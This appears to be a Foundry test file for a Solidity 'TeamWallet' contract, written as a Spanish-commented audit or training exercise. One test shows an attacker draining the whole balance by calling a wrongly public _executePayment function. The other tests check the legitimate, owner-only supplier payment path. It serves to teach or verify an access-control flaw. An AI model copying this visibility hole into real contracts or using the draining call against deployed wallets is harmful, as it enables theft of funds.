// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/10_TeamWallet.sol";

contract Test10_TeamWallet is Test {
    TeamWallet public wallet;
    address public owner;
    address public approvedSupplier;
    address public attacker;

    uint256 public constant INITIAL_BALANCE = 10 ether;

    function setUp() public {
        owner           = makeAddr("owner");
        approvedSupplier = makeAddr("supplier");
        attacker        = makeAddr("attacker");

        vm.deal(owner, INITIAL_BALANCE);
        vm.prank(owner);
        wallet = new TeamWallet{value: INITIAL_BALANCE}();

        // El owner aprueba un proveedor legítimo
        vm.prank(owner);
        wallet.approveSupplier(approvedSupplier);
    }

    /// @notice A-10-01: _executePayment está declarada public.
    ///         Cualquier dirección puede llamarla directamente, saltándose
    ///         onlyOwner y la comprobación de proveedor aprobado.
    function test_publicExecutePayment_anyoneCanStealFunds() public {
        uint256 walletBefore   = address(wallet).balance;
        uint256 attackerBefore = attacker.balance;

        assertEq(walletBefore, INITIAL_BALANCE, "Wallet tiene fondos");
        assertFalse(wallet.approvedSuppliers(attacker), "Atacante NO es proveedor aprobado");

        // El atacante llama directamente a _executePayment (¡debería ser internal!)
        // sin ser owner y sin ser proveedor aprobado
        vm.prank(attacker);
        wallet._executePayment(payable(attacker), INITIAL_BALANCE);

        assertEq(
            address(wallet).balance,
            0,
            "Wallet vaciada por atacante externo"
        );
        assertEq(
            attacker.balance - attackerBefore,
            INITIAL_BALANCE,
            "Atacante robo todos los fondos via _executePayment public"
        );

        emit log_named_uint("ETH robado por atacante", attacker.balance - attackerBefore);
    }

    /// @notice Verificar que el flujo legítimo de pago funciona correctamente
    function test_paySupplier_legitimateFlow() public {
        uint256 supplierBefore = approvedSupplier.balance;

        vm.prank(owner);
        wallet.paySupplier(payable(approvedSupplier), 1 ether);

        assertEq(
            approvedSupplier.balance - supplierBefore,
            1 ether,
            "Proveedor aprobado cobro correctamente"
        );
        assertEq(wallet.paymentCount(), 1);
    }

    /// @notice Solo el owner puede usar paySupplier (la ruta legítima está protegida)
    function test_paySupplier_onlyOwner_reverts() public {
        vm.prank(attacker);
        vm.expectRevert("Not owner");
        wallet.paySupplier(payable(attacker), 1 ether);
    }

    /// @notice Solo proveedores aprobados pueden recibir pagos por la ruta legítima
    function test_paySupplier_unapprovedSupplier_reverts() public {
        vm.prank(owner);
        vm.expectRevert("Supplier not approved");
        wallet.paySupplier(payable(attacker), 1 ether);
    }
}
